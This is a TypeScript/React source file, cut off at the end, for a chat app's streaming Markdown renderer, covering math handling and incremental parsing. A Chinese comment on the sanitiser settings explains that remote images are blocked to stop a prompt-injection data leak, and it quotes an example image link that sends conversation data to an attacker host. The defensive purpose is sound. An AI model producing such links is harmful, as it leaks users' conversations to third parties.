import {
  type ComponentProps,
  type ComponentType,
  type CSSProperties,
  createContext,
  isValidElement,
  memo,
  type ReactNode,
  useCallback,
  useContext,
  useLayoutEffect,
  useMemo,
  useRef,
  useState,
  useSyncExternalStore,
} from "react";
import { harden } from "rehype-harden";
import {
  Block,
  type BlockProps,
  CodeBlock,
  defaultRehypePlugins,
  defaultRemarkPlugins,
  type PluginConfig,
  parseMarkdownIntoBlocks,
  Streamdown,
} from "streamdown";
import { CopyButton } from "@/components/ui/copy-button";
import { useExternalConnection } from "@/hooks";
import { cjkFriendlyEmphasis } from "@/lib/chat/cjk-emphasis";
import { escapeUnknownTags } from "@/lib/chat/escape-unknown-tags";
import {
  createIncrementalBlockParser,
  mergeDisplayMathBlocks,
} from "@/lib/chat/incremental-blocks";
import {
  classifyIncrementalBlock,
  mergeIncrementalHast,
} from "@/lib/chat/incremental-hast";
import {
  createParagraphChunkState,
  isIncrementalParagraphShape,
  lineMayBecomeBlockMarker,
  splitIncrementalParagraph,
} from "@/lib/chat/incremental-paragraph";
import {
  type MdTail,
  MdTailContext,
  registerMdIncremental,
  withMdCache,
} from "@/lib/chat/md-cache";
import { installReadingTypography } from "@/lib/chat/reading-typography";
import { remarkCjkAutolinks } from "@/lib/chat/remark-cjk-autolinks";
import {
  createIncrementalStabilizer,
  stabilizeStreamingMarkdown,
} from "@/lib/chat/smooth-reveal";
import { STREAMDOWN_ZH } from "@/lib/chat/streamdown-zh";
import { useSmoothText } from "@/lib/chat/use-smooth-text";
import { useWordFading, withWordFade } from "@/lib/chat/word-fade";
import { workspaceLinks } from "@/lib/chat/workspace-links";
import { useDeclaredBotId } from "@/lib/conversations/active-bot";

installReadingTypography();
registerMdIncremental({
  classify: classifyIncrementalBlock,
  merge: mergeIncrementalHast,
});

const FENCE_LINE_RE = /^ {0,3}(?:```|~~~)/gm;
const BACKTICK_FENCE_RE = /```/g;
const COMPLEX_FENCE_RE = /`{4,}|~{3,}/;
const ANCHOR_TAG_RE = /<a\s/i;
const SEAL_MIN_CHUNK = 256;
const INCREMENTAL_PARAGRAPH_MIN_CONTENT = 320;

const NO_MATH_PLUGINS: PluginConfig = {};
const DEFAULT_REMARK_PLUGINS: NonNullable<
  ComponentProps<typeof Streamdown>["remarkPlugins"]
> = [
  ...Object.values(defaultRemarkPlugins),
  remarkCjkAutolinks as unknown as NonNullable<
    ComponentProps<typeof Streamdown>["remarkPlugins"]
  >[number],
];

/**
 * Markdown 渲染的默认 rehype 链：保留 Streamdown 的 raw + sanitize，但把 harden 换成更严格的策略。
 * 远程图片默认全部拦截（只允许同源地址：相对路径或同源绝对 URL），data: 图片也关闭，防止提示注入通过
 * `![](https://attacker/?d=...)` 把对话内容外泄；链接仍允许 http(s) 与自定义协议。
 */
const MARKDOWN_ORIGIN =
  typeof window !== "undefined" ? window.location.origin : "http://localhost";
const SAFE_MARKDOWN_REHYPE_PLUGINS: NonNullable<
  ComponentProps<typeof Streamdown>["rehypePlugins"]
> = [
  defaultRehypePlugins.raw,
  defaultRehypePlugins.sanitize,
  [
    harden,
    {
      defaultOrigin: MARKDOWN_ORIGIN,
      allowedLinkPrefixes: ["*"],
      allowedImagePrefixes: ["/"],
      allowedProtocols: ["*"],
      allowDataImages: false,
    },
  ],
];

let loadedMathPlugin: PluginConfig["math"] | null = null;
let defaultMathPlugins: PluginConfig | null = null;
let mathLoadPromise: Promise<void> | null = null;
const mathListeners = new Set<() => void>();

function subscribeMathPlugin(listener: () => void): () => void {
  mathListeners.add(listener);
  return () => mathListeners.delete(listener);
}

function subscribeNoop(): () => void {
  return () => {};
}

function getMathPluginSnapshot(): PluginConfig["math"] | null {
  return loadedMathPlugin;
}

function getNullMathPlugin(): PluginConfig["math"] | null {
  return null;
}

function getMathPluginServerSnapshot(): PluginConfig["math"] | null {
  return null;
}

function requestMathPlugin(): void {
  if (loadedMathPlugin || mathLoadPromise || typeof window === "undefined") {
    return;
  }
  mathLoadPromise = Promise.all([
    import("@streamdown/math"),
    import("katex/dist/katex.min.css").catch(() => null),
  ])
    .then(([{ createMathPlugin }]) => {
      loadedMathPlugin = createMathPlugin({ singleDollarTextMath: true });
      defaultMathPlugins = { math: loadedMathPlugin };
      for (const listener of mathListeners) listener();
    })
    .catch(() => {
      mathLoadPromise = null;
    });
}

/** 仅供测试读取或验证懒加载数学插件状态。 */
export function hasLoadedMathPlugin(): boolean {
  return loadedMathPlugin !== null;
}

const CURRENCY_NUM_RE = /^(\d[\d,]*(?:\.\d+)?)/;
const NON_LATEX_PROSE_WORD_RE =
  /(?<!\\)\b(?:and|or|to|vs|per|from|for|with|at|in|on|of|the|a|an|usd|eur|gbp|rmb|cny|jpy|hkd|off|each|mo|month|yr|year)\b/i;
const JSON_SCHEMA_META_IDENT_RE =
  /^(?:ref|defs|schema|id|anchor|dynamicRef|dynamicAnchor|recursiveRef|recursiveAnchor|vocabulary|comment)(?:$|[^A-Za-z0-9_^=<>+\-*])/;
const CJK_OR_FULLWIDTH_RE = /[\u2E80-\u9FFF\u3000-\u303F\uFF00-\uFFEF]/;
const LATEX_TEXT_CMD_RE =
  /\\(?:text|mbox|textrm|textbf|textit|mathsf|mathtt|operatorname)\s*\{/;
const IDENT_WITH_TRAILING_PUNCT_RE = /^[A-Za-z_][A-Za-z0-9_]*[,;:.)\]?!]+$/;
const IDENT_PROPERTY_CHAIN_RE =
  /^[A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)+$/;
const ENV_PATH_RE = /^[A-Z_][A-Z0-9_]{2,}(?:\/[A-Za-z0-9_.-]+)+/;
const HALF_OPEN_INTERVAL_RE =
  /^(?:\[[^[\]()]+,[^[\]()]+\)|\([^[\]()]+,[^[\]()]+])$/;

function isEscapedAt(text: string, index: number): boolean {
  let slashes = 0;
  for (let i = index - 1; i >= 0 && text[i] === "\\"; i--) {
    slashes++;
  }
  return slashes % 2 === 1;
}

function paragraphEnd(text: string, from: number): number {
  const idx = text.indexOf("\n\n", from);
  return idx === -1 ? text.length : idx;
}

function skipInlineCode(text: string, start: number, limit: number): number {
  let ticks = 0;
  while (start + ticks < limit && text[start + ticks] === "`") ticks++;
  if (ticks === 0) return -1;
  let pos = start + ticks;
  while (pos < limit) {
    if (text[pos] === "`") {
      let run = 0;
      while (pos + run < limit && text[pos + run] === "`") run++;
      if (run === ticks) return pos + run;
      pos += run;
      continue;
    }
    pos++;
  }
  return -1;
}

function findNextSingleDollar(
  text: string,
  from: number,
  limit: number,
): number {
  let pos = from;
  while (pos < limit) {
    const ch = text[pos];
    if (ch === "`" && !isEscapedAt(text, pos)) {
      const codeEnd = skipInlineCode(text, pos, limit);
      if (codeEnd !== -1) {
        pos = codeEnd;
        continue;
      }
    }
    if (ch === "$" && !isEscapedAt(text, pos)) {
      if (text[pos + 1] === "$") {
        pos += 2;
        while (pos < limit) {
          if (
            text[pos] === "$" &&
            text[pos + 1] === "$" &&
            !isEscapedAt(text, pos)
          ) {
            pos += 2;
            break;
          }
          pos++;
        }
        continue;
      }
      return pos;
    }
    pos++;
  }
  return -1;
}

function skipLinkDestination(
  text: string,
  index: number,
  limit: number,
): number {
  if (
    text[index] !== "]" ||
    text[index + 1] !== "(" ||
    isEscapedAt(text, index)
  ) {
    return -1;
  }
  let depth = 1;
  let j = index + 2;
  while (j < limit && depth > 0) {
    if (text[j] === "(" && !isEscapedAt(text, j)) depth++;
    else if (text[j] === ")" && !isEscapedAt(text, j)) depth--;
    j++;
  }
  return depth === 0 ? j : -1;
}

type FenceState = { char: string; len: number };

function stepFenceLine(
  text: string,
  lineStart: number,
  inFence: FenceState | null,
): { line: string; nextIndex: number; inFence: FenceState | null } {
  const lineEndIdx = text.indexOf("\n", lineStart);
  const nextIndex = lineEndIdx === -1 ? text.length : lineEndIdx + 1;
  const line = text.slice(lineStart, nextIndex);
  const fenceMatch = line.match(/^ {0,3}(`{3,}|~{3,})(.*)$/);
  if (inFence) {
    const closes =
      fenceMatch?.[1]?.[0] === inFence.char &&
      (fenceMatch[1]?.length ?? 0) >= inFence.len &&
      (fenceMatch[2] ?? "").trim() === "";
    return { line, nextIndex, inFence: closes ? null : inFence };
  }
  const fenceSeq = fenceMatch?.[1];
  const fenceRest = fenceMatch?.[2] ?? "";
  if (fenceSeq && (fenceSeq[0] !== "`" || !fenceRest.includes("`"))) {
    return {
      line,
      nextIndex,
      inFence: { char: fenceSeq[0] ?? "`", len: fenceSeq.length },
    };
  }
  return { line, nextIndex, inFence: null };
}

function hasUnbalancedParens(inner: string): boolean {
  if (
    HALF_OPEN_INTERVAL_RE.test(inner) ||
    inner.includes("\\left") ||
    inner.includes("\\right")
  ) {
    return false;
  }
  let depth = 0;
  for (let idx = 0; idx < inner.length; idx++) {
    const ch = inner[idx];
    if (ch === "(" && !isEscapedAt(inner, idx)) {
      depth++;
    } else if (ch === ")" && !isEscapedAt(inner, idx)) {
      depth--;
      if (depth < 0) return true;
    }
  }
  return depth !== 0;
}

function shouldEscapeSingleDollarPair(
  inner: string,
  afterClose: string,
): boolean {
  if (inner.length === 0 || /^\s/.test(inner) || /\s$/.test(inner)) {
    return true;
  }
  if (/^[A-Za-z0-9_$]/.test(afterClose)) {
    return true;
  }
  if (CJK_OR_FULLWIDTH_RE.test(inner) && !LATEX_TEXT_CMD_RE.test(inner)) {
    return true;
  }
  if (JSON_SCHEMA_META_IDENT_RE.test(inner)) {
    return true;
  }
  if (
    /^_[A-Za-z0-9_]+/.test(inner) ||
    IDENT_WITH_TRAILING_PUNCT_RE.test(inner) ||
    IDENT_PROPERTY_CHAIN_RE.test(inner) ||
    ENV_PATH_RE.test(inner)
  ) {
    return true;
  }
  if (hasUnbalancedParens(inner)) {
    return true;
  }

  const numMatch = inner.match(CURRENCY_NUM_RE);
  if (numMatch) {
    const numStr = numMatch[1] ?? "";
    const between = inner.slice(numStr.length);
    const afterNum = between[0] ?? "";
    const nextAfterNum = between[1] ?? "";
    const isMathFollow =
      afterNum === "^" ||
      afterNum === "_" ||
      afterNum === "\\" ||
      afterNum === "=" ||
      afterNum === "<" ||
      afterNum === ">" ||
      afterNum === "*" ||
      afterNum === "(" ||
      afterNum === "{" ||
      (/[a-zA-Z]/.test(afterNum) &&
        !(/[kKmMbBtT]/.test(afterNum) && !/[a-zA-Z0-9_]/.test(nextAfterNum)));

    if (!isMathFollow) {
      const looksLikeInlineMath =
        between === ""
          ? numStr.length === 1 && !/\d/.test(afterClose)
          : !/\d/.test(afterClose) &&
            !CJK_OR_FULLWIDTH_RE.test(between) &&
            !NON_LATEX_PROSE_WORD_RE.test(between) &&
            /[=^_\\<>+\-*/()]/.test(between) &&
            !/^\s*[)\],.;:!?~\u2013\u2014]/.test(between);
      if (!looksLikeInlineMath) {
        return true;
      }
    }
  }

  return false;
}

/**
 * 保护正文里的普通美元金额（`$100`、`$100-$200`）、JSON Schema 关键字（`$ref`、`$defs`、`$schema`、`$id`）、
 * 捕获组占位符（`$1`）以及紧贴标识符的编程变量（`$foo`、`bar$baz`），避免 `singleDollarTextMath`
 * 将多个 `$` 误配对成 KaTeX 公式；同时保持 `$x + y = 1$`、`$\alpha$`、`$x^2$`、`$$...$$` 与代码块原样无损。
 */
export function guardCurrencyDollars(markdown: string): string {
  if (!markdown.includes("$")) return markdown;
  const out: string[] = [];
  let i = 0;
  let inFence: FenceState | null = null;
  let paraLimit = paragraphEnd(markdown, 0);

  while (i < markdown.length) {
    const atLineStart = i === 0 || markdown[i - 1] === "\n";
    if (atLineStart) {
      const wasInFence = inFence !== null;
      const step = stepFenceLine(markdown, i, inFence);
      if (wasInFence || step.inFence !== null) {
        inFence = step.inFence;
        out.push(step.line);
        i = step.nextIndex;
        if (wasInFence && inFence === null) {
          paraLimit = paragraphEnd(markdown, i);
        }
        continue;
      }
      if (i >= paraLimit) {
        paraLimit = paragraphEnd(markdown, i);
      }
    }

    const ch = markdown[i] ?? "";
    if (ch === "`" && !isEscapedAt(markdown, i)) {
      const codeEnd = skipInlineCode(markdown, i, paraLimit);
      if (codeEnd !== -1) {
        out.push(markdown.slice(i, codeEnd));
        i = codeEnd;
        continue;
      }
    }

    const linkEnd = skipLinkDestination(markdown, i, paraLimit);
    if (linkEnd !== -1) {
      out.push(markdown.slice(i, linkEnd));
      i = linkEnd;
      continue;
    }

    if (ch === "$" && !isEscapedAt(markdown, i)) {
      if (markdown[i + 1] === "$") {
        let j = i + 2;
        let closed = false;
        while (j < markdown.length) {
          if (
            markdown[j] === "$" &&
            markdown[j + 1] === "$" &&
            !isEscapedAt(markdown, j)
          ) {
            j += 2;
            closed = true;
            break;
          }
          j++;
        }
        if (closed) {
          out.push(markdown.slice(i, j));
          i = j;
          if (i >= paraLimit) {
            paraLimit = paragraphEnd(markdown, i);
          }
        } else {
          out.push(markdown.slice(i, paraLimit));
          i = paraLimit;
        }
        continue;
      }

      // 前导紧贴标识符/数字（如 `foo$bar`、`item$1`）绝非行内公式起点
      if (i > 0 && /[A-Za-z0-9_$]/.test(markdown[i - 1] ?? "")) {
        out.push("\\$");
        i++;
        continue;
      }

      const lineEndIdx = markdown.indexOf("\n", i + 1);
      const lineLimit =
        lineEndIdx === -1 ? paraLimit : Math.min(paraLimit, lineEndIdx);
      const closeIdx = findNextSingleDollar(markdown, i + 1, lineLimit);
      if (closeIdx === -1) {
        out.push("\\$");
        i++;
        continue;
      }

      const inner = markdown.slice(i + 1, closeIdx);
      const afterClose = markdown[closeIdx + 1] ?? "";
      if (shouldEscapeSingleDollarPair(inner, afterClose)) {
        out.push("\\$");
        i++;
        continue;
      }

      // 合法行内公式整对保留并跳过闭合 `$`，防止后续单立 `$foo` 与该闭合 `$` 错位配对
      out.push(markdown.slice(i, closeIdx + 1));
      i = closeIdx + 1;
      continue;
    }

    out.push(ch);
    i++;
  }
  return out.join("");
}

/**
 * 将围栏代码与行内代码之外已闭合的 `\[...\]`、同行 `\(...\)` 以及独占一行的单行 `$$...$$`
 * 规范化为 `@streamdown/math` 原生可渲染的块级/行内公式语法。
 */
export function normalizeTexMathDelimiters(markdown: string): string {
  if (
    !markdown.includes("\\[") &&
    !markdown.includes("\\(") &&
    !markdown.includes("$$")
  ) {
    return markdown;
  }

  const out: string[] = [];
  let i = 0;
  let inFence: FenceState | null = null;

  const findUnescapedClose = (
    closeChar: "]" | ")",
    from: number,
    limit: number,
  ): number => {
    let pos = from;
    let localFence: FenceState | null = null;
    while (pos < limit) {
      if (pos === 0 || markdown[pos - 1] === "\n") {
        const step = stepFenceLine(markdown, pos, localFence);
        if (localFence !== null || step.inFence !== null) {
          localFence = step.inFence;
          pos = step.nextIndex;
          continue;
        }
      }
      if (
        markdown[pos] === "\\" &&
        markdown[pos + 1] === closeChar &&
        !isEscapedAt(markdown, pos)
      ) {
        return pos;
      }
      pos++;
    }
    return -1;
  };

  while (i < markdown.length) {
    const atLineStart = i === 0 || markdown[i - 1] === "\n";
    if (atLineStart) {
      const wasInFence = inFence !== null;
      const step = stepFenceLine(markdown, i, inFence);
      if (wasInFence || step.inFence !== null) {
        inFence = step.inFence;
        out.push(step.line);
        i = step.nextIndex;
        continue;
      }

      // 独占一行的 `$$ formula $$` 展开为多行 `$$\nformula\n$$`，确保触发 KaTeX displayMode
      const lineEnd = markdown.indexOf("\n", i);
      const rawLine =
        lineEnd === -1 ? markdown.slice(i) : markdown.slice(i, lineEnd);
      const singleLineDisplay = /^([ ]{0,3})\$\$([^\n$]+?)\$\$[ \t]*$/.exec(
        rawLine,
      );
      if (singleLineDisplay?.[2]?.trim()) {
        const indent = singleLineDisplay[1] ?? "";
        const formula = singleLineDisplay[2].trim();
        out.push(`${indent}$$\n${formula}\n$$`);
        if (lineEnd !== -1) {
          out.push("\n");
          i = lineEnd + 1;
        } else {
          i = markdown.length;
        }
        continue;
      }
    }

    const ch = markdown[i] ?? "";
    if (ch === "`" && !isEscapedAt(markdown, i)) {
      const paraLim = paragraphEnd(markdown, i);
      const codeEnd = skipInlineCode(markdown, i, paraLim);
      if (codeEnd !== -1) {
        out.push(markdown.slice(i, codeEnd));
        i = codeEnd;
        continue;
      }
    }

    const linkEnd = skipLinkDestination(markdown, i, paragraphEnd(markdown, i));
    if (linkEnd !== -1) {
      out.push(markdown.slice(i, linkEnd));
      i = linkEnd;
      continue;
    }

    if (ch === "\\" && !isEscapedAt(markdown, i)) {
      const next = markdown[i + 1];
      if (next === "[") {
        const closeIdx = findUnescapedClose("]", i + 2, markdown.length);
        if (closeIdx !== -1) {
          const formula = markdown.slice(i + 2, closeIdx).trim();
          if (formula.length > 0) {
            const currentOut = out.join("");
            const prefix =
              currentOut.length === 0 || currentOut.endsWith("\n\n")
                ? ""
                : currentOut.endsWith("\n")
                  ? "\n"
                  : "\n\n";
            let resumeIdx = closeIdx + 2;
            while (
              resumeIdx < markdown.length &&
              (markdown[resumeIdx] === " " || markdown[resumeIdx] === "\t")
            ) {
              resumeIdx++;
            }
            const nextCh = markdown[resumeIdx];
            const suffix =
              nextCh === undefined ? "" : nextCh === "\n" ? "" : "\n\n";
            out.push(`${prefix}$$\n${formula}\n$$${suffix}`);
            i = resumeIdx;
            continue;
          }
        }
      } else if (next === "(") {
        const lineEnd = markdown.indexOf("\n", i + 2);
        const limit = lineEnd === -1 ? markdown.length : lineEnd;
        const closeIdx = findUnescapedClose(")", i + 2, limit);
        if (closeIdx !== -1) {
          const formula = markdown.slice(i + 2, closeIdx).trim();
          if (formula.length > 0 && !formula.includes("$")) {
            out.push(`$${formula}$`);
            i = closeIdx + 2;
            continue;
          }
        }
      }
    }

    out.push(ch);
    i++;
  }

  return out.join("");
}

/**
 * 判断预处理后的 Markdown 是否包含真实 LaTeX 数学语法（`$$...$$` 或正文中成对的 `$...$`）。
 * 跳过围栏代码块、行内反引号、Markdown 链接目标以及被 `guardCurrencyDollars` 转义的 `\$`。
 */
export function containsMathSyntax(markdown: string): boolean {
  if (!markdown.includes("$")) return false;
  let i = 0;
  let inFence: FenceState | null = null;
  let paraLimit = paragraphEnd(markdown, 0);

  while (i < markdown.length) {
    const atLineStart = i === 0 || markdown[i - 1] === "\n";
    if (atLineStart) {
      const wasInFence = inFence !== null;
      const step = stepFenceLine(markdown, i, inFence);
      if (wasInFence || step.inFence !== null) {
        inFence = step.inFence;
        i = step.nextIndex;
        if (wasInFence && inFence === null) {
          paraLimit = paragraphEnd(markdown, i);
        }
        continue;
      }
      if (i >= paraLimit) {
        paraLimit = paragraphEnd(markdown, i);
      }
    }

    const ch = markdown[i];
    if (ch === "`" && !isEscapedAt(markdown, i)) {
      const codeEnd = skipInlineCode(markdown, i, paraLimit);
      if (codeEnd !== -1) {
        i = codeEnd;
        continue;
      }
    }

    const linkEnd = skipLinkDestination(markdown, i, paraLimit);
    if (linkEnd !== -1) {
      i = linkEnd;
      continue;
    }

    if (ch === "$" && !isEscapedAt(markdown, i)) {
      if (markdown[i + 1] === "$") {
        return true;
      }
      const closeIdx = findNextSingleDollar(markdown, i + 1, paraLimit);
      if (
        closeIdx !== -1 &&
        markdown.slice(i + 1, closeIdx).trim().length > 0
      ) {
        return true;
      }
    }

    i++;
  }
  return false;
}

export function preprocessMarkdownText(
  markdown: string,
  bot: string | undefined,
  origin: string,
): string {
  return workspaceLinks(
    cjkFriendlyEmphasis(
      normalizeTexMathDelimiters(
        guardCurrencyDollars(escapeUnknownTags(markdown)),
      ),
    ),
    bot,
    origin,
  );
}

/**
 * 流式 Markdown 预处理增量封口器：
 * 在安全的空行段落边界封口稳定前缀，避免 60fps 流式长回复每帧对全文重复跑预处理。
 * 与整段重跑结果保持严格逐字符等价；非安全边界自动回退整段处理。
 */
export function createIncrementalMarkdownPreprocess() {
  let stableRaw = "";
  let stableOut = "";
  let lastRaw = "";
  let lastOut = "";
  let lastBot: string | undefined;
  let lastOrigin = "";
  let hasLast = false;

  const reset = () => {
    stableRaw = "";
    stableOut = "";
    hasLast = false;
  };

  const preprocess = (
    markdown: string,
    bot: string | undefined,
    origin: string,
    live: boolean,
  ): string => {
    if (
      hasLast &&
      markdown === lastRaw &&
      bot === lastBot &&
      origin === lastOrigin
    ) {
      return lastOut;
    }
    if (bot !== lastBot || origin !== lastOrigin) {
      reset();
    }
    if (!live) {
      reset();
      const full = preprocessMarkdownText(markdown, bot, origin);
      lastRaw = markdown;
      lastOut = full;
      lastBot = bot;
      lastOrigin = origin;
      hasLast = true;
      return full;
    }
    if (stableRaw.length > 0 && !markdown.startsWith(stableRaw)) {
      reset();
    }
    // 尝试将稳定前缀推进到最后一个安全的 `\n\n` 段落边界
    if (markdown.length - stableRaw.length >= SEAL_MIN_CHUNK) {
      let searchFrom = markdown.length - 1;
      while (searchFrom > stableRaw.length + 1) {
        const boundary = markdown.lastIndexOf("\n\n", searchFrom);
        if (boundary <= stableRaw.length) break;
        const candidateEnd = boundary + 2;
        const nextChar = markdown[candidateEnd];
        const prevChar = boundary > 0 ? markdown[boundary - 1] : "";
        if (
          nextChar !== undefined &&
          !/\s/.test(nextChar) &&
          prevChar !== "(" &&
          prevChar !== "["
        ) {
          const added = markdown.slice(stableRaw.length, candidateEnd);
          if (
            !COMPLEX_FENCE_RE.test(added) &&
            !ANCHOR_TAG_RE.test(added) &&
            !added.includes("\\[") &&
            !added.includes("$$")
          ) {
            const fenceLines = added.match(FENCE_LINE_RE)?.length ?? 0;
            const backticks = added.match(BACKTICK_FENCE_RE)?.length ?? 0;
            if (fenceLines === backticks && backticks % 2 === 0) {
              stableOut += preprocessMarkdownText(added, bot, origin);
              stableRaw = markdown.slice(0, candidateEnd);
              break;
            }
          }
        }
        searchFrom = boundary - 1;
      }
    }
    const tailRaw =
      stableRaw.length > 0 ? markdown.slice(stableRaw.length) : markdown;
    const out =
      stableRaw.length > 0
        ? stableOut + preprocessMarkdownText(tailRaw, bot, origin)
        : preprocessMarkdownText(tailRaw, bot, origin);
    lastRaw = markdown;
    lastOut = out;
    lastBot = bot;
    lastOrigin = origin;
    hasLast = true;
    return out;
  };
  return Object.assign(preprocess, {
    reset: () => {
      reset();
      lastRaw = "";
      lastOut = "";
      lastBot = undefined;
      lastOrigin = "";
    },
    stableOutLength: () => stableOut.length,
  });
}

type DisplayMathLayout = {
  scale: number;
  height: number;
  hasTag: boolean;
  tagWidth?: string;
};

const mathElementListeners = new Map<Element, () => void>();
const activeMathListeners = new Set<() => void>();
let sharedMathResizeObserver: ResizeObserver | null = null;
let sharedMathObserverCtor: typeof ResizeObserver | null = null;

function observeDisplayMathElements(
  elements: readonly Element[],
  listener: () => void,
): () => void {
  if (typeof ResizeObserver === "undefined" || elements.length === 0) {
    return () => {};
  }
  if (!sharedMathResizeObserver || sharedMathObserverCtor !== ResizeObserver) {
    sharedMathObserverCtor = ResizeObserver;
    sharedMathResizeObserver = new ResizeObserver((entries) => {
      if (!entries || entries.length === 0) {
        for (const callback of activeMathListeners) callback();
        return;
      }
      const notified = new Set<() => void>();
      for (const entry of entries) {
        const callback = mathElementListeners.get(entry.target);
        if (callback) notified.add(callback);
      }
      for (const callback of notified) callback();
    });
  }
  activeMathListeners.add(listener);
  for (const element of elements) {
    mathElementListeners.set(element, listener);
    sharedMathResizeObserver.observe(element);
  }
  return () => {
    activeMathListeners.delete(listener);
    for (const element of elements) {
      mathElementListeners.delete(element);
      sharedMathResizeObserver?.unobserve?.(element);
    }
    if (activeMathListeners.size === 0) {
      sharedMathResizeObserver?.disconnect();
      sharedMathResizeObserver = null;
      sharedMathObserverCtor = null;
    }
  };
}

/**
 * 超宽块级数学公式（Display Math）等比缩放容器：
 * 通过模块级共享 `ResizeObserver`（零 `MutationObserver`）测量容器可用宽度与公式实际宽度，
 * 超宽时自动按 `available / contentWidth` 等比缩小，防止横向撑爆对话气泡。
 */
export function DisplayMath({
  children,
  className,
  ...rest
}: ComponentProps<"span">) {
  const frameRef = useRef<HTMLSpanElement | null>(null);
  const contentRef = useRef<HTMLSpanElement | null>(null);
  const [layout, setLayout] = useState<DisplayMathLayout>({
    scale: 1,
    height: 0,
    hasTag: false,
  });

  const update = useCallback(() => {
    const frameEl = frameRef.current;
    const contentEl = contentRef.current;
    if (!frameEl || !contentEl) return;
    const tag = contentEl.querySelector<HTMLElement>(".katex-html > .tag");
    const hasTag = tag !== null;
    const nextTagPx = tag?.offsetWidth ?? 0;
    const prevTagPx = tag
      ? Number.parseFloat(
          contentEl.style.getPropertyValue("--math-tag-width"),
        ) || 0
      : 0;
    const htmlWidth = tag?.parentElement?.offsetWidth ?? 0;
    const available = frameEl.clientWidth;
    const contentWidth = contentEl.offsetWidth;
    const contentHeight = contentEl.offsetHeight;
    const delta = nextTagPx - prevTagPx;
    const minWidth = htmlWidth < contentWidth ? contentWidth : available;
    const width =
      delta && htmlWidth
        ? Math.max(minWidth, htmlWidth + 2 * delta)
        : contentWidth;
    const scale =
      width > 0 && available > 0 ? Math.min(1, available / width) : 1;
    const height = contentHeight > 0 ? contentHeight * scale : 0;
    const tagWidth = tag ? `${nextTagPx}px` : undefined;
    setLayout((previous) =>
      previous.scale === scale &&
      previous.height === height &&
      previous.hasTag === hasTag &&
      previous.tagWidth === tagWidth
        ? previous
        : { scale, height, hasTag, tagWidth },
    );
  }, []);

  useLayoutEffect(() => {
    const frameEl = frameRef.current;
    const contentEl = contentRef.current;
    if (!frameEl || !contentEl) return;
    let cancelled = false;
    const stopObserving = observeDisplayMathElements(
      [frameEl, contentEl],
      update,
    );
    update();
    if (typeof document !== "undefined" && document.fonts?.ready) {
      void document.fonts.ready.then(() => {
        if (!cancelled) update();
      });
    }
    return () => {
      cancelled = true;
      stopObserving();
    };
  }, [update]);

  const prevChildrenRef = useRef(children);
  useLayoutEffect(() => {
    if (prevChildrenRef.current === children) return;
    prevChildrenRef.current = children;
    update();
  }, [children, update]);

  const ready = layout.height > 0;
  const contentStyle: CSSProperties = {
    ...(ready
      ? { transform: `translateX(-50%) scale(${layout.scale})` }
      : layout.scale < 1
        ? { transform: `scale(${layout.scale})` }
        : undefined),
    ...(layout.tagWidth !== undefined
      ? ({ "--math-tag-width": layout.tagWidth } as CSSProperties)
      : undefined),
  };

  return (
    <span
      className="chat-math-fit"
      data-has-tag={layout.hasTag ? "true" : undefined}
      data-math-ready={ready ? "true" : undefined}
      data-math-scale={layout.scale}
      data-testid="display-math-fit"
      ref={frameRef}
      style={ready ? { height: `${layout.height}px` } : undefined}
    >
      <span
        className="chat-math-fit-content"
        ref={contentRef}
        style={contentStyle}
      >
        <span className={className ?? "katex-display"} {...rest}>
          {children}
        </span>
      </span>
    </span>
  );
}

const WordFadeTailContext = createContext<{ active: boolean } | null>(null);

const EMPTY_COMPONENTS_FOR_INLINE: NonNullable<BlockProps["components"]> = {};
const inlineParagraphComponentCache = new WeakMap<
  object,
  NonNullable<BlockProps["components"]>
>();

function InlineParagraph({
  children,
}: {
  children?: ReactNode;
  node?: unknown;
}) {
  return <>{children}</>;
}

/**
 * Unified code-block copy via `@/lib/clipboard` (desktop bridge → Web API → DOM fallback),
 * replacing Streamdown's vendor `navigator.clipboard.writeText` button without changing layout slot.
 */
function MarkdownCodeWithBridge({
  className,
  children,
  "data-block": dataBlock,
}: ComponentProps<"code"> & {
  node?: unknown;
  "data-block"?: boolean;
}) {
  if (!dataBlock) {
    return (
      <code
        className={`rounded bg-muted px-1.5 py-0.5 font-mono text-sm${className ? ` ${className}` : ""}`}
        data-streamdown="inline-code"
      >
        {children}
      </code>
    );
  }
  const match = className?.match(/language-([^\s]+)/);
  const language = match?.[1] ?? "";
  const code =
    isValidElement<{ children?: unknown }>(children) &&
    typeof children.props.children === "string"
      ? children.props.children
      : typeof children === "string"
        ? children
        : "";
  return (
    <CodeBlock className={className} code={code} language={language}>
      <CopyButton
        aria-label={STREAMDOWN_ZH.copyCode}
        data-streamdown="code-block-copy-button"
        size="xs"
        title={STREAMDOWN_ZH.copyCode}
        value={code}
        variant="ghost"
      />
    </CodeBlock>
  );
}

function inlineComponentsFor(
  components: BlockProps["components"],
): NonNullable<BlockProps["components"]> {
  const base = (components ?? EMPTY_COMPONENTS_FOR_INLINE) as object;
  let cached = inlineParagraphComponentCache.get(base);
  if (!cached) {
    const merged = {
      ...((components ?? {}) as Record<string, unknown>),
      p: InlineParagraph,
    };
    cached = merged as unknown as NonNullable<BlockProps["components"]>;
    inlineParagraphComponentCache.set(base, cached);
  }
  return cached;
}

type IncrementalParagraphState = {
  text: string;
  shapeOk: boolean;
  chunks: ReturnType<typeof createParagraphChunkState>;
};

/**
 * 长段落的流式增量块：把已封口的句段渲染成稳定的 memo 子树（每段内容不变，React 直接跳过），
 * 只有仍在成长的尾段逐帧重新解析。视觉上仍是一个 `<p>`，不改变段落内联排版与间距。
 */
function IncrementalParagraphBlock({
  plugins,
  props,
}: {
  plugins: NonNullable<BlockProps["rehypePlugins"]>;
  props: BlockProps;
}) {
  const stateRef = useRef<IncrementalParagraphState | null>(null);
  const { content, components, index, isIncomplete, ...rest } = props;
  let state = stateRef.current;
  if (!state || !content.startsWith(state.text)) {
    state = {
      text: content,
      shapeOk: isIncrementalParagraphShape(content),
      chunks: createParagraphChunkState(),
    };
    stateRef.current = state;
  } else if (content !== state.text) {
    const appended = content.slice(state.text.length);
    if (!state.shapeOk) {
      if (content.length < 64 || /[\n\r]/.test(appended)) {
        state.shapeOk = isIncrementalParagraphShape(content);
      }
    } else if (/[\n\r]|:::|<!--|\[\^|\t/.test(appended)) {
      state.shapeOk = isIncrementalParagraphShape(content);
    } else {
      const lastLine = content.slice(content.lastIndexOf("\n") + 1);
      if (lineMayBecomeBlockMarker(lastLine)) {
        state.shapeOk = isIncrementalParagraphShape(content);
      }
    }
    state.text = content;
  }
  if (
    !state.shapeOk ||
